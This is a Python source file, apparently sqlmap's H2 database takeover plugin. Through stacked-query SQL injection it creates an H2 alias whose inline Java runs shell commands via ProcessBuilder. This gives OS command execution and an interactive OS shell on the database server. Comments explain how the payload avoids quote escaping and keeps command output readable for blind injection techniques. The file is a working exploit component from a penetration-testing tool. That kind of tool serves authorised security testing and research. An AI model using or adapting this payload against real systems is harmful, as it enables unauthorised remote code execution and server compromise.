#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

from lib.core.common import Backend
from lib.core.common import randomStr
from lib.core.data import conf
from lib.core.data import kb
from lib.core.enums import OS
from lib.core.exception import SqlmapUnsupportedFeatureException
from lib.request import inject
from plugins.generic.takeover import Takeover as GenericTakeover

class Takeover(GenericTakeover):
    def osCmd(self):
        self._createExecAlias()

        try:
            self.runCmd(conf.osCmd)
        finally:
            self._dropExecAlias()

    def osShell(self):
        self._createExecAlias()

        try:
            self.shell()
        finally:
            self._dropExecAlias()

    def _createExecAlias(self):
        # NOTE: H2 compiles an inline Java source alias that shells out; the $$-delimited body avoids
        # single-quote escaping and survives stacked-query injection intact
        if not kb.get("h2ExecAlias"):
            kb.h2ExecAlias = randomStr(lowercase=True)
            argv = '"cmd.exe","/c"' if Backend.isOs(OS.WINDOWS) else '"/bin/sh","-c"'
            # NOTE: ProcessBuilder().start() is used instead of Runtime.exec() because 'exec' is an SQL
            # statement keyword that sqlmap's cleanQuery() would upper-case and break the case-sensitive Java
            # NOTE: output is being kept (inside of a system property) because techniques like boolean-based
            # blind evaluate the same call in each of requests, while the command has to be run only once
            source = 'String x(String k,String c) throws Exception { synchronized(System.class) { String r=System.getProperty("%s",""); if(!r.startsWith(k)) { r=k+new String(new ProcessBuilder(new String[]{%s,c}).start().getInputStream().readAllBytes()); System.setProperty("%s",r); } return r.substring(k.length()); } }' % (kb.h2ExecAlias, argv, kb.h2ExecAlias)
            inject.goStacked("CREATE ALIAS IF NOT EXISTS %s AS $$ %s $$" % (kb.h2ExecAlias, source))

    def _dropExecAlias(self):
        if kb.get("h2ExecAlias"):
            self.h2ExecCmd("")      # NOTE: removes the kept output
            inject.goStacked("DROP ALIAS IF EXISTS %s" % kb.h2ExecAlias, silent=True)
            kb.h2ExecAlias = None

    def h2ExecCmd(self, cmd, silent=False):
        self._createExecAlias()
        inject.goStacked("CALL %s('%s','%s')" % (kb.h2ExecAlias, randomStr(), cmd.replace("'", "''")))

    def h2EvalCmd(self, cmd, first=None, last=None):
        self._createExecAlias()
        return inject.getValue("%s('%s','%s')" % (kb.h2ExecAlias, randomStr(), cmd.replace("'", "''")), resumeValue=False, safeCharEncode=False)

    def osPwn(self):
        errMsg = "on H2 it is not possible to establish an "
        errMsg += "out-of-band connection"
        raise SqlmapUnsupportedFeatureException(errMsg)

    def osSmb(self):
        errMsg = "on H2 it is not possible to establish an "
        errMsg += "out-of-band connection"
        raise SqlmapUnsupportedFeatureException(errMsg)
